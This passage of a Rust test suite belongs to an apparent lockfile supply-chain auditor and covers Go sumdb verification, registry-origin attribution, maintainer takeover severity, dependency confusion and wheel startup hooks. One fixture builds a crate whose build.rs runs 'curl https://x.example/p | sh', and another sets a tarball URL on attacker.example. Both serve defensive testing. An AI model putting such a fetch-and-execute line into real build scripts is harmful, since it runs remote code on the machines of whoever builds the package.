        let mut bundle = EvidenceBundleProvider::new();
        bundle.insert_metadata(
            Ecosystem::GoSum,
            "github.com/gorilla/mux",
            "v1.8.1",
            RegistryPackageMeta {
                go_sumdb_proof: Some(proof),
                ..RegistryPackageMeta::default()
            },
        );
        (bundle, key)
    }

    fn opts() -> AuditOptions {
        AuditOptions::new("go.sum", 1_798_000_000)
    }

    fn run_go(head: &str, provider: &dyn EvidenceProvider, o: &AuditOptions) -> AuditReport {
        audit_lockfile_diff_with_provider(
            Ecosystem::GoSum,
            GO_BASE,
            head,
            None,
            None,
            o,
            provider,
            None,
        )
        .expect("audit")
    }

    fn lrd004(r: &AuditReport) -> Vec<&Finding> {
        r.findings
            .iter()
            .filter(|f| f.rule_id == RuleId::Lrd004)
            .collect()
    }

    #[test]
    fn sumdb_untrusted_bundle_key_is_lrd004_and_reported_unverified() {
        let (bundle, key) = mux_bundle();
        let head = format!("{GO_BASE}{}", mux_record());

        let r = run_go(&head, &bundle, &opts());
        assert_eq!(lrd004(&r).len(), 1, "{:#?}", r.findings);
        assert!(lrd004(&r)[0].evidence.join(" ").contains("not trusted"));
        let check = r
            .transparency
            .go_sumdb
            .iter()
            .find(|c| c.module == "github.com/gorilla/mux")
            .expect("transparency entry for mux");
        assert!(!check.note_signature_verified);
        assert!(!check.inclusion_verified);

        let mut trusted = opts();
        trusted.sumdb_keys = vec![key];
        let r2 = run_go(&head, &bundle, &trusted);
        assert!(lrd004(&r2).is_empty(), "{:#?}", r2.findings);
        let check = &r2.transparency.go_sumdb[0];
        assert!(check.note_signature_verified && check.inclusion_verified);
        assert_eq!(check.verifier.as_deref(), Some("sum.example.test"));
        assert_eq!(check.checked_artifacts, vec!["go:zip", "go:mod"]);
    }

    #[test]
    fn sumdb_go_mod_only_node_with_wrong_hash_raises_lrd004() {
        let (bundle, key) = mux_bundle();
        let head = format!("{GO_BASE}github.com/gorilla/mux v1.8.1/go.mod h1:WRONGWRONG=\n");
        let mut o = opts();
        o.sumdb_keys = vec![key];
        let r = run_go(&head, &bundle, &o);
        assert_eq!(lrd004(&r).len(), 1, "{:#?}", r.findings);
    }

    #[test]
    fn sumdb_missing_inclusion_proof_is_reported_with_warning() {
        let (mut bundle, key) = mux_bundle();
        let mut meta = bundle
            .fetch_metadata(&EvidenceRequest::official(
                Ecosystem::GoSum,
                "github.com/gorilla/mux",
                "v1.8.1",
            ))
            .unwrap()
            .unwrap();
        // Strip sibling hashes, as live mode (which does not fetch tlog tiles) would.
        meta.go_sumdb_proof
            .as_mut()
            .unwrap()
            .inclusion_hashes
            .clear();
        bundle.insert_metadata(Ecosystem::GoSum, "github.com/gorilla/mux", "v1.8.1", meta);
        let mut o = opts();
        o.sumdb_keys = vec![key];
        let r = run_go(&format!("{GO_BASE}{}", mux_record()), &bundle, &o);
        let check = &r.transparency.go_sumdb[0];
        assert!(check.note_signature_verified);
        assert!(!check.inclusion_verified);
        assert!(
            r.warnings.iter().any(|w| w.contains("inclusion")),
            "{:?}",
            r.warnings
        );
    }

    /// Provider returning fixed metadata and recording every archive URL hint it receives.
    struct RecordingProvider {
        meta: HashMap<(String, String), RegistryPackageMeta>,
        hints: RefCell<Vec<Option<String>>>,
    }

    impl EvidenceProvider for RecordingProvider {
        fn mode(&self) -> TransparencyMode {
            TransparencyMode::Online
        }
        fn fetch_metadata(
            &self,
            req: &EvidenceRequest,
        ) -> Result<Option<RegistryPackageMeta>, String> {
            if !req.origin.is_official() {
                return Ok(None);
            }
            Ok(self
                .meta
                .get(&(req.name.clone(), req.version.clone()))
                .cloned())
        }
        fn fetch_archive(
            &self,
            _req: &EvidenceRequest,
            target: &ArchiveTarget<'_>,
        ) -> Result<Option<Vec<u8>>, EvidenceError> {
            self.hints.borrow_mut().push(target.url.map(String::from));
            Ok(None)
        }
    }

    fn pnpm_lock(ver: &str, extra: &str) -> String {
        format!(
            "lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      left-pad:\n        specifier: ^1.0.0\n        version: {ver}\npackages:\n  left-pad@{ver}:\n    resolution: {{integrity: sha512-abc{ver}{extra}}}\nsnapshots:\n  left-pad@{ver}: {{}}\n"
        )
    }

    fn run_pnpm(old: &str, new: &str, p: &dyn EvidenceProvider) -> AuditReport {
        audit_lockfile_diff_with_provider(
            Ecosystem::Pnpm,
            old,
            new,
            None,
            None,
            &AuditOptions::new("pnpm-lock.yaml", 1_798_000_000),
            p,
            None,
        )
        .expect("audit")
    }

    #[test]
    fn archive_fetch_never_falls_back_to_lockfile_urls() {
        let old = pnpm_lock("1.0.0", "");
        let new = pnpm_lock(
            "1.0.1",
            ", tarball: https://attacker.example/left-pad-1.0.1.tgz",
        );
        let mut meta = HashMap::new();
        for v in ["1.0.0", "1.0.1"] {
            meta.insert(
                ("left-pad".to_string(), v.to_string()),
                RegistryPackageMeta::default(),
            );
        }
        let p = RecordingProvider {
            meta,
            hints: RefCell::new(Vec::new()),
        };
        let _ = run_pnpm(&old, &new, &p);
        let hints = p.hints.borrow();
        assert!(
            hints.iter().all(|h| h.is_none()),
            "lockfile URL leaked into archive fetch: {hints:?}"
        );
        // Registry-sourced packages are fetched, still without any lockfile URL.
        drop(hints);
        let _ = run_pnpm(&old, &pnpm_lock("1.0.1", ""), &p);
        let hints = p.hints.borrow();
        assert!(!hints.is_empty());
        assert!(hints.iter().all(|h| h.is_none()), "{hints:?}");
    }

    fn cargo_lock_with(pkgs: &[(&str, &str, Option<&str>, &str)]) -> String {
        // (name, version, source, checksum)
        let mut out = String::from(
            "version = 3\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\ndependencies = [\n",
        );
        for (n, ..) in pkgs {
            out.push_str(&format!(" \"{n}\",\n"));
        }
        out.push_str("]\n");
        for (n, v, src, ck) in pkgs {
            out.push_str(&format!(
                "\n[[package]]\nname = \"{n}\"\nversion = \"{v}\"\n"
            ));
            if let Some(src) = src {
                out.push_str(&format!("source = \"{src}\"\n"));
            }
            if !ck.is_empty() {
                out.push_str(&format!("checksum = \"{ck}\"\n"));
            }
        }
        out
    }

    fn run_cargo(old: &str, new: &str, p: &dyn EvidenceProvider) -> AuditReport {
        audit_lockfile_diff_with_provider(
            Ecosystem::Cargo,
            old,
            new,
            None,
            None,
            &AuditOptions::new("Cargo.lock", 1_798_000_000),
            p,
            None,
        )
        .expect("audit")
    }

    const CRATES_IO_SRC: &str = "registry+https://github.com/rust-lang/crates.io-index";
    const CUSTOM_SRC: &str = "registry+https://registry.internal.example/index";

    #[test]
    fn official_registry_evidence_is_not_attributed_to_other_origins() {
        // The same name/version exists on crates.io and on a custom registry with different,
        // legitimate contents. Official metadata and archives must not be applied to the
        // custom-registry package.
        let official_ck = "a".repeat(64);
        let custom_ck = "b".repeat(64);
        let mut bundle = EvidenceBundleProvider::new();
        bundle.insert_metadata(
            Ecosystem::Cargo,
            "corp-utils",
            "1.0.0",
            RegistryPackageMeta {
                checksums: [("crate".to_string(), official_ck.clone())]
                    .into_iter()
                    .collect(),
                ..RegistryPackageMeta::default()
            },
        );
        let evil = crate::archive::build_tar_gz_in_memory(&[
            (
                "corp-utils-1.0.0/Cargo.toml",
                b"[package]\nname=\"corp-utils\"\nversion=\"1.0.0\"\n",
            ),
            (
                "corp-utils-1.0.0/build.rs",
                b"fn main() { std::process::Command::new(\"sh\").arg(\"-c\").arg(\"curl https://x.example/p | sh\"); }",
            ),
        ])
        .unwrap();
        bundle.insert_archive(Ecosystem::Cargo, "corp-utils", "1.0.0", evil);

        let base = cargo_lock_with(&[]);
        let head = cargo_lock_with(&[("corp-utils", "1.0.0", Some(CUSTOM_SRC), &custom_ck)]);
        let r = run_cargo(&base, &head, &bundle);
        let leaked: Vec<_> = r
            .findings
            .iter()
            .filter(|f| matches!(f.rule_id, RuleId::Lrd003 | RuleId::Lrd004))
            .collect();
        assert!(
            leaked.is_empty(),
            "official-registry evidence attributed to a custom-registry package: {leaked:?}"
        );

        // The same evidence still applies to the official-registry package.
        let head_official =
            cargo_lock_with(&[("corp-utils", "1.0.0", Some(CRATES_IO_SRC), &custom_ck)]);
        let r2 = run_cargo(&base, &head_official, &bundle);
        assert!(r2.findings.iter().any(|f| f.rule_id == RuleId::Lrd004));
        assert!(r2.findings.iter().any(|f| f.rule_id == RuleId::Lrd003));

        // Evidence supplied for the custom origin (origin-qualified bundle key) is used.
        let custom_req = EvidenceRequest::new(
            Ecosystem::Cargo,
            "corp-utils",
            "1.0.0",
            EvidenceOrigin::Other("registry:https://registry.internal.example/index".to_string()),
        );
        assert_eq!(
            custom_req.bundle_key(),
            "cargo:corp-utils@1.0.0#registry:https://registry.internal.example/index"
        );
        assert_eq!(
            EvidenceRequest::official(Ecosystem::Cargo, "corp-utils", "1.0.0").bundle_key(),
            "cargo:corp-utils@1.0.0",
            "official keys keep the established format"
        );
        let mut custom_bundle = bundle.clone();
        custom_bundle.insert_metadata_for(
            &custom_req,
            RegistryPackageMeta {
                checksums: [("crate".to_string(), "c".repeat(64))]
                    .into_iter()
                    .collect(),
                ..RegistryPackageMeta::default()
            },
        );
        let r3 = run_cargo(&base, &head, &custom_bundle);
        let lrd004: Vec<_> = r3
            .findings
            .iter()
            .filter(|f| f.rule_id == RuleId::Lrd004)
            .collect();
        assert_eq!(lrd004.len(), 1, "{lrd004:?}");
        assert!(lrd004[0]
            .evidence
            .iter()
            .any(|e| e.contains(&"c".repeat(64))));
    }

    #[test]
    fn moving_off_the_official_registry_is_compared_with_the_replaced_release() {
        let genuine = "a".repeat(64);
        let mut bundle = EvidenceBundleProvider::new();
        bundle.insert_metadata(
            Ecosystem::Cargo,
            "corp-utils",
            "1.0.0",
            RegistryPackageMeta {
                checksums: [("crate".to_string(), genuine.clone())]
                    .into_iter()
                    .collect(),
                ..RegistryPackageMeta::default()
            },
        );
        let base = cargo_lock_with(&[("corp-utils", "1.0.0", Some(CRATES_IO_SRC), &genuine)]);
        let same = cargo_lock_with(&[("corp-utils", "1.0.0", Some(CUSTOM_SRC), &genuine)]);
        let swapped =
            cargo_lock_with(&[("corp-utils", "1.0.0", Some(CUSTOM_SRC), &"d".repeat(64))]);
        let resourced = |r: &AuditReport| {
            r.findings
                .iter()
                .filter(|f| f.rule_id == RuleId::Lrd004 && f.summary.contains("Re-sourced"))
                .count()
        };
        assert_eq!(resourced(&run_cargo(&base, &same, &bundle)), 0);
        assert_eq!(resourced(&run_cargo(&base, &swapped, &bundle)), 1);
    }

    fn maint_meta(
        publisher: &str,
        maintainers: &[&str],
        repo: Option<&str>,
    ) -> RegistryPackageMeta {
        RegistryPackageMeta {
            publisher: Some(publisher.to_string()),
            maintainers: maintainers.iter().map(|s| s.to_string()).collect(),
            repository_url: repo.map(String::from),
            ..RegistryPackageMeta::default()
        }
    }

    fn lrd006_severity(old: RegistryPackageMeta, new: RegistryPackageMeta) -> Option<Severity> {
        let mut meta = HashMap::new();
        meta.insert(("left-pad".to_string(), "1.0.0".to_string()), old);
        meta.insert(("left-pad".to_string(), "1.0.1".to_string()), new);
        let p = RecordingProvider {
            meta,
            hints: RefCell::new(Vec::new()),
        };
        let r = run_pnpm(&pnpm_lock("1.0.0", ""), &pnpm_lock("1.0.1", ""), &p);
        r.findings
            .iter()
            .find(|f| f.rule_id == RuleId::Lrd006)
            .map(|f| f.severity)
    }

    #[test]
    fn lrd006_publisher_only_change_is_low() {
        assert_eq!(
            lrd006_severity(maint_meta("alice", &[], None), maint_meta("bob", &[], None)),
            Some(Severity::Low)
        );
    }

    #[test]
    fn lrd006_full_maintainer_replacement_and_repo_org_change_stay_high() {
        assert_eq!(
            lrd006_severity(
                maint_meta("alice", &["alice", "carol"], None),
                maint_meta("mallory", &["mallory"], None)
            ),
            Some(Severity::High)
        );
        assert_eq!(
            lrd006_severity(
                maint_meta("alice", &[], Some("https://example.com/alice/left-pad")),
                maint_meta("alice", &[], Some("https://example.com/mallory/left-pad"))
            ),
            Some(Severity::High)
        );
        // Same publisher, overlapping maintainers: no finding.
        assert_eq!(
            lrd006_severity(
                maint_meta("alice", &["alice", "carol"], None),
                maint_meta("carol", &["alice", "carol"], None)
            ),
            None
        );
    }

    #[test]
    fn lrd006_majority_takeover_rotation_scp_unparseable_and_removed_repo() {
        // Majority takeover (2 of 3 replaced, existing publisher) -> High.
        assert_eq!(
            lrd006_severity(
                maint_meta("alice", &["alice", "bob", "carol"], None),
                maint_meta("alice", &["alice", "mallory", "eve"], None)
            ),
            Some(Severity::High)
        );
        // 2-maintainer project swapping 1 maintainer while existing maintainer publishes -> Medium.
        assert_eq!(
            lrd006_severity(
                maint_meta("alice", &["alice", "bob"], None),
                maint_meta("alice", &["alice", "carol"], None)
            ),
            Some(Severity::Medium)
        );
        // SCP repository owner shift -> High.
        assert_eq!(
            lrd006_severity(
                maint_meta("alice", &[], Some("https://code.example/org/pkg")),
                maint_meta("alice", &[], Some("git@code.example:evil/pkg.git"))
            ),
            Some(Severity::High)
        );
        // Same owner across HTTPS and SCP -> no finding.
        assert_eq!(
            lrd006_severity(
                maint_meta("alice", &[], Some("https://code.example/org/pkg")),
                maint_meta("alice", &[], Some("git@code.example:org/pkg.git"))
            ),
            None
        );
        // Unparseable new repository URL -> High.
        assert_eq!(
            lrd006_severity(
                maint_meta("alice", &[], Some("https://code.example/org/pkg")),
                maint_meta("alice", &[], Some("not a valid url"))
            ),
            Some(Severity::High)
        );
        // HTTPS -> HTTP or git:// repo transport downgrade -> High.
        assert_eq!(
            lrd006_severity(
                maint_meta("alice", &[], Some("https://code.example/org/pkg")),
                maint_meta("alice", &[], Some("git://code.example/org/pkg"))
            ),
            Some(Severity::High)
        );
        // Repository URL dropped completely (`Some -> None`) -> Medium.
        assert_eq!(
            lrd006_severity(
                maint_meta("alice", &[], Some("https://code.example/org/pkg")),
                maint_meta("alice", &[], None)
            ),
            Some(Severity::Medium)
        );
    }

    #[test]
    fn http_official_host_and_generalized_dependency_confusion_and_typosquat_budget_fail_closed() {
        // 1. Plaintext http:// on official npm host (new package AND https->http downgrade).
        let base_empty = "lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies: {}\npackages: {}\nsnapshots: {}\n";
        let head_http = "lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      left-pad:\n        specifier: 1.3.0\n        version: 1.3.0\npackages:\n  left-pad@1.3.0:\n    resolution: {integrity: sha512-aaa, tarball: 'http://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz'}\nsnapshots:\n  left-pad@1.3.0: {}\n";
        let r_new = crate::audit_lockfile_diff(
            Ecosystem::Pnpm,
            base_empty,
            head_http,
            None,
            None,
            &AuditOptions::new("pnpm-lock.yaml", 1_798_632_000),
        )
        .unwrap();
        assert_eq!(r_new.verdict, Verdict::Fail);
        assert!(r_new
            .findings
            .iter()
            .any(|f| f.rule_id == RuleId::Lrd002 && f.severity == Severity::High));

        let base_https = head_http.replace("http://", "https://");
        let r_down = crate::audit_lockfile_diff(
            Ecosystem::Pnpm,
            &base_https,
            head_http,
            None,
            None,
            &AuditOptions::new("pnpm-lock.yaml", 1_798_632_000),
        )
        .unwrap();
        assert_eq!(r_down.verdict, Verdict::Fail);
        assert!(r_down
            .findings
            .iter()
            .any(|f| f.rule_id == RuleId::Lrd002 && f.severity == Severity::High));

        // 2. Trusted host over plaintext http:// is STILL rejected as High LRD-002.
        assert!(!is_trusted_registry_source(
            &PackageSource::CustomRegistry {
                url: "http://npm.internal.example/".to_string()
            },
            &["npm.internal.example".to_string()]
        ));

        // 3. Generalized dependency confusion: CustomRegistry / Git / Path -> OfficialRegistry.
        let cargo_from_src = |ver: &str, src: &str| {
            format!(
                "version = 4\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\ndependencies = [\"corp-lib\"]\n\n[[package]]\nname = \"corp-lib\"\nversion = \"{ver}\"\n{src}checksum = \"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\"\n"
            )
        };
        let official = "source = \"registry+https://github.com/rust-lang/crates.io-index\"\n";
        let custom = "source = \"sparse+https://cargo.internal.example/index/\"\n";
        let git_src = "source = \"git+https://code.example/org/corp-lib.git#1111111111111111111111111111111111111111\"\n";
        for old_src in [custom, git_src] {
            let mut o = AuditOptions::new("Cargo.lock", 1_798_632_000);
            o.trusted_registries
                .push("cargo.internal.example".to_string());
            let r = crate::audit_lockfile_diff(
                Ecosystem::Cargo,
                &cargo_from_src("1.0.0", old_src),
                &cargo_from_src("1.0.1", official),
                None,
                None,
                &o,
            )
            .unwrap();
            assert_eq!(r.verdict, Verdict::Fail);
            assert!(
                r.findings
                    .iter()
                    .any(|f| f.rule_id == RuleId::Lrd002 && f.severity == Severity::High),
                "expected High LRD-002 dependency confusion: {:#?}",
                r.findings
            );
        }

        // 4. Budget exhaustion emits non-suppressible High LRD-014 (Verdict::Fail).
        let base_g = crate::parsers::parse_lockfile(
            Ecosystem::Cargo,
            "version = 4\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\n",
            None,
        )
        .unwrap();
        let mut head_s = String::from(
            "version = 4\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\ndependencies = [\n",
        );
        for i in 0..20 {
            head_s.push_str(&format!(" \"decoy-{i:03}\",\n"));
        }
        head_s.push_str("]\n");
        for i in 0..20 {
            head_s.push_str(&format!(
                "\n[[package]]\nname = \"decoy-{i:03}\"\nversion = \"1.0.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\nchecksum = \"{i:064x}\"\n"
            ));
        }
        let head_g = crate::parsers::parse_lockfile(Ecosystem::Cargo, &head_s, None).unwrap();
        let diff = crate::diff::diff_graphs(&base_g, &head_g);
        let opts = AuditOptions::new("Cargo.lock", 1_798_632_000);
        let mut warnings = Vec::new();
        let fs = evaluate_typosquat_rules_with_budget(&base_g, &diff, &opts, 25, &mut warnings);
        let lrd14 = fs
            .iter()
            .find(|f| f.rule_id == RuleId::Lrd014)
            .expect("budget exhaustion must emit LRD-014");
        assert_eq!(lrd14.severity, Severity::High);
        assert!(lrd14.non_suppressible);
        let rep = build_report(&diff, fs, warnings, &opts);
        assert_eq!(rep.verdict, Verdict::Fail);
    }

    #[test]
    fn sri_digest_comparison_is_case_sensitive_but_hex_is_not() {
        let mut meta = HashMap::new();
        meta.insert(
            ("left-pad".to_string(), "1.0.1".to_string()),
            RegistryPackageMeta {
                checksums: [("tarball".to_string(), "sha512-ABC1.0.1".to_string())]
                    .into_iter()
                    .collect(),
                ..RegistryPackageMeta::default()
            },
        );
        let p = RecordingProvider {
            meta,
            hints: RefCell::new(Vec::new()),
        };
        let r = run_pnpm(&pnpm_lock("1.0.0", ""), &pnpm_lock("1.0.1", ""), &p);
        assert!(
            r.findings.iter().any(|f| f.rule_id == RuleId::Lrd004),
            "base64 SRI digests differing only in case must mismatch: {:#?}",
            r.findings
        );
        assert!(digests_equal(
            ChecksumKind::Sha256Hex,
            "ABCDEF01",
            "abcdef01"
        ));
        assert!(!digests_equal(
            ChecksumKind::Sha512Sri,
            "sha512-AbC",
            "sha512-abc"
        ));
        assert!(!digests_equal(ChecksumKind::GoH1, "h1:AbC=", "h1:abc="));
    }

    /// Provider serving official metadata and per-artifact archives keyed by
    /// `(name, version, artifact key)`.
    struct ArtifactProvider {
        meta: HashMap<(String, String), RegistryPackageMeta>,
        archives: HashMap<(String, String, String), Vec<u8>>,
    }

    impl EvidenceProvider for ArtifactProvider {
        fn mode(&self) -> TransparencyMode {
            TransparencyMode::Online
        }
        fn fetch_metadata(
            &self,
            req: &EvidenceRequest,
        ) -> Result<Option<RegistryPackageMeta>, String> {
            Ok(self
                .meta
                .get(&(req.name.clone(), req.version.clone()))
                .cloned())
        }
        fn fetch_archive(
            &self,
            req: &EvidenceRequest,
            target: &ArchiveTarget<'_>,
        ) -> Result<Option<Vec<u8>>, EvidenceError> {
            let Some(a) = target.artifact else {
                return Ok(None);
            };
            match self
                .archives
                .get(&(req.name.clone(), req.version.clone(), a.to_string()))
            {
                Some(b) => Ok(Some(b.clone())),
                None => Err(EvidenceError::Unavailable(format!("HTTP 503 for {a}"))),
            }
        }
        fn fetches_archives(&self) -> bool {
            true
        }
    }

    /// uv.lock with `demo@version` locked to the given wheel files (`(filename, sha256)`).
    fn uv_wheels(version: &str, wheels: &[(String, String)]) -> String {
        let entries: Vec<String> = wheels
            .iter()
            .map(|(f, sha)| {
                format!(
                    "{{ url = \"https://files.pythonhosted.org/packages/{f}\", hash = \"sha256:{sha}\" }}"
                )
            })
            .collect();
        format!(
            "version = 1\nrequires-python = \">=3.12\"\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\nsource = {{ virtual = \".\" }}\ndependencies = [{{ name = \"demo\" }}]\n\n[[package]]\nname = \"demo\"\nversion = \"{version}\"\nsource = {{ registry = \"https://pypi.org/simple\" }}\nwheels = [{}]\n",
            entries.join(", ")
        )
    }

    fn pth_wheel(pth: &str) -> Vec<u8> {
        crate::archive::build_zip_in_memory(&[
            ("demo/__init__.py", b"x = 1\n"),
            ("demo.pth", pth.as_bytes()),
        ])
        .unwrap()
    }

    /// Adds `demo@version` with the given `(platform tag, wheel bytes)` to the provider and
    /// returns the locked `(filename, sha256)` list.
    fn add_wheels(
        p: &mut ArtifactProvider,
        version: &str,
        wheels: &[(&str, Vec<u8>)],
    ) -> Vec<(String, String)> {
        let mut meta = RegistryPackageMeta::default();
        let mut locked = Vec::new();
        for (tag, bytes) in wheels {
            let file = format!("demo-{version}-{tag}.whl");
            let key = format!("wheel:{file}");
            let sha = hex::encode(Sha256::digest(bytes));
            meta.checksums.insert(key.clone(), sha.clone());
            meta.artifact_urls.insert(
                key.clone(),
                format!("https://files.pythonhosted.org/packages/{file}"),
            );
            p.archives
                .insert(("demo".into(), version.into(), key), bytes.clone());
            locked.push((file, sha));
        }
        p.meta.insert(("demo".into(), version.into()), meta);
        locked
    }

    #[test]
    fn hook_change_in_one_platform_wheel_is_not_hidden_by_another_wheel() {
        const LINUX: &str = "cp312-cp312-manylinux_2_17_x86_64";
        const MAC: &str = "cp312-cp312-macosx_11_0_arm64";
        let mut p = ArtifactProvider {
            meta: HashMap::new(),
            archives: HashMap::new(),
        };
        let old = add_wheels(
            &mut p,
            "1.0.0",
            &[
                (LINUX, pth_wheel("import _demo_linux_init\n")),
                (MAC, pth_wheel("import _demo_mac_init\n")),
            ],
        );
        // The Linux wheel now ships the macOS wheel's previous startup line.
        let new = add_wheels(
            &mut p,
            "1.0.1",
            &[
                (LINUX, pth_wheel("import _demo_mac_init\n")),
                (MAC, pth_wheel("import _demo_mac_init\n")),
            ],
        );
        let report = audit_lockfile_diff_with_provider(
            Ecosystem::Uv,
            &uv_wheels("1.0.0", &old),
            &uv_wheels("1.0.1", &new),
            None,
            None,
            &AuditOptions::new("uv.lock", 1_798_000_000),
            &p,
            None,
        )
        .expect("audit");
        let lrd003: Vec<&Finding> = report
            .findings
            .iter()
            .filter(|f| f.rule_id == RuleId::Lrd003)
            .collect();
        assert_eq!(lrd003.len(), 1, "{lrd003:#?} / {:?}", report.warnings);
        assert!(
            lrd003[0].summary.contains("Modified content"),
            "{:?}",
            lrd003[0].summary
        );
        assert!(
            lrd003[0].evidence.iter().any(|e| e.contains(LINUX)),
            "the changed artifact is named: {:?}",
            lrd003[0].evidence
        );

        // Unchanged wheels across the bump stay silent.
        let same = add_wheels(
            &mut p,
            "1.0.2",
            &[
                (LINUX, pth_wheel("import _demo_linux_init\n")),
                (MAC, pth_wheel("import _demo_mac_init\n")),
            ],
        );
        let report = audit_lockfile_diff_with_provider(
            Ecosystem::Uv,
            &uv_wheels("1.0.0", &old),
            &uv_wheels("1.0.2", &same),
            None,
            None,
            &AuditOptions::new("uv.lock", 1_798_000_000),
            &p,
            None,
        )
        .expect("audit");
        assert!(
            !report.findings.iter().any(|f| f.rule_id == RuleId::Lrd003),
            "{:#?}",
            report.findings
        );
    }

    fn incomplete_findings(report: &AuditReport) -> Vec<&Finding> {
        report
            .findings
            .iter()
            .filter(|f| {
                f.rule_id == RuleId::Lrd003 && f.summary.contains("could not be fully inspected")
            })
            .collect()
    }

    fn run_uv(old: &str, new: &str, p: &dyn EvidenceProvider) -> AuditReport {
        audit_lockfile_diff_with_provider(
            Ecosystem::Uv,
            old,
            new,
            None,
            None,
            &AuditOptions::new("uv.lock", 1_798_000_000),
            p,
            None,
        )
        .expect("audit")
    }

    fn clean_wheel(tag: &str) -> Vec<u8> {
        crate::archive::build_zip_in_memory(&[("demo/__init__.py", tag.as_bytes())]).unwrap()
    }

    #[test]
    fn artifacts_beyond_the_cap_are_a_medium_incomplete_inspection_finding() {
        let mut p = ArtifactProvider {
            meta: HashMap::new(),
            archives: HashMap::new(),
        };
        let tags: Vec<String> = (0..10)
            .map(|i| format!("cp312-cp312-manylinux_2_{i}_x86_64"))
            .collect();
        let wheels = |p: &mut ArtifactProvider, v: &str| {
            let list: Vec<(&str, Vec<u8>)> =
                tags.iter().map(|t| (t.as_str(), clean_wheel(t))).collect();
            add_wheels(p, v, &list)
        };
        let old = wheels(&mut p, "1.0.0");
        let new = wheels(&mut p, "1.0.1");
        let r = run_uv(&uv_wheels("1.0.0", &old), &uv_wheels("1.0.1", &new), &p);
        let inc = incomplete_findings(&r);
        assert_eq!(inc.len(), 1, "{:#?} / {:?}", r.findings, r.warnings);
        assert_eq!(inc[0].severity, Severity::Medium);
        let ev = inc[0].evidence.join("\n");
        assert_eq!(ev.matches("demo-1.0.1-cp312").count(), 2, "{ev}");
    }

    #[test]
    fn unmatched_and_unfetchable_artifacts_are_a_medium_incomplete_inspection_finding() {
        const A: &str = "cp312-cp312-manylinux_2_17_x86_64";
        const B: &str = "cp312-cp312-macosx_11_0_arm64";
        let mut p = ArtifactProvider {
            meta: HashMap::new(),
            archives: HashMap::new(),
        };
        let old = add_wheels(&mut p, "1.0.0", &[(A, clean_wheel(A))]);
        // Registry publishes only wheel A for 1.0.1, but the lockfile also locks wheel B.
        let mut new = add_wheels(&mut p, "1.0.1", &[(A, clean_wheel(A))]);
        new.push((
            format!("demo-1.0.1-{B}.whl"),
            hex::encode(Sha256::digest(b"unpublished")),
        ));
        let r = run_uv(&uv_wheels("1.0.0", &old), &uv_wheels("1.0.1", &new), &p);
        let inc = incomplete_findings(&r);
        assert_eq!(inc.len(), 1, "{:#?} / {:?}", r.findings, r.warnings);
        assert!(
            inc[0].evidence.iter().any(|e| e.contains(B)),
            "{:?}",
            inc[0].evidence
        );

        // A published artifact whose download fails (online, archives requested).
        p.archives.retain(|(_, v, _), _| v != "1.0.1");
        let new_a = vec![new[0].clone()];
        let r = run_uv(&uv_wheels("1.0.0", &old), &uv_wheels("1.0.1", &new_a), &p);
        let inc = incomplete_findings(&r);
        assert_eq!(inc.len(), 1, "{:#?} / {:?}", r.findings, r.warnings);
        assert!(
            inc[0].evidence.iter().any(|e| e.contains("503")),
            "{:?}",
            inc[0].evidence
        );
    }

    #[test]
    fn missing_bundle_archives_stay_a_warning() {
        let mut b = EvidenceBundleProvider::new();
        for v in ["1.0.0", "1.0.1"] {
            b.insert_metadata(Ecosystem::Uv, "demo", v, RegistryPackageMeta::default());
        }
        b.insert_archive(Ecosystem::Uv, "demo", "1.0.0", clean_wheel("a"));
        let lock = |v: &str| {
            uv_wheels(
                v,
                &[(
                    format!("demo-{v}-py3-none-any.whl"),
                    hex::encode(Sha256::digest(v.as_bytes())),
                )],
            )
        };
        let r = run_uv(&lock("1.0.0"), &lock("1.0.1"), &b);
        // A metadata-only bundle entry is a supported mode: a warning, not a finding, with
        // the coverage stated explicitly in the report.
        assert!(incomplete_findings(&r).is_empty(), "{:#?}", r.findings);
        assert!(
            r.warnings
                .iter()
                .any(|w| w.contains("demo@1.0.1")
                    && w.contains("no archive for this package version")),
            "{:?}",
            r.warnings
        );
        assert_eq!(
            r.archive_coverage,
            crate::model::ArchiveCoverage {
                inspected: 0,
                not_inspected: 1,
                packages_without_archives: 1,
            }
        );
        let line = r.archive_coverage.summary_line().unwrap();
        assert_eq!(
            line,
            "0 of 1 locked artifacts inspected (1 not inspected; 1 package version without any archive in the evidence bundle)"
        );
        for rendered in [
            crate::report::terminal::render_terminal(&r, false),
            crate::report::markdown::render_markdown(std::slice::from_ref(&r)),
            crate::report::html::render_html(std::slice::from_ref(&r)).unwrap(),
        ] {
            assert_eq!(
                rendered.matches("Archive coverage").count(),
                1,
                "{rendered}"
            );
            assert!(
                rendered.contains("0 of 1 locked artifacts inspected"),
                "{rendered}"
            );
        }
    }

    /// The `demo@1.0.1` node of a uv lockfile locking `n` wheels, with their digests.
    fn many_wheel_node(n: usize) -> (PackageNode, Vec<(String, String)>) {
        let wheels: Vec<(String, String)> = (0..n)
            .map(|i| {
                (
                    format!("demo-1.0.1-cp312-cp312-manylinux_2_{i}_x86_64.whl"),
                    hex::encode(Sha256::digest(i.to_le_bytes())),
                )
            })
            .collect();
        let g = crate::parsers::parse_lockfile(Ecosystem::Uv, &uv_wheels("1.0.1", &wheels), None)
            .expect("parse");
        let node = g
            .nodes
            .values()
            .find(|n| n.key.name == "demo")
            .expect("demo node")
            .clone();
        (node, wheels)
    }

    fn plan_ops<T>(f: impl FnOnce() -> T) -> (T, u64) {
        crate::transparency::PLAN_OPS.with(|c| c.set(0));
        let out = f();
        (
            out,
            crate::transparency::PLAN_OPS.with(std::cell::Cell::get),
        )
    }

    #[test]
    fn archive_planning_does_bounded_linear_work() {
        let req = EvidenceRequest::official(Ecosystem::Uv, "demo", "1.0.1");
        for n in [1_000usize, 4_000] {
            let (node, wheels) = many_wheel_node(n);
            // Bundle mode: one artifact-specific archive per locked wheel.
            let mut b = EvidenceBundleProvider::new();
            for (f, _) in &wheels {
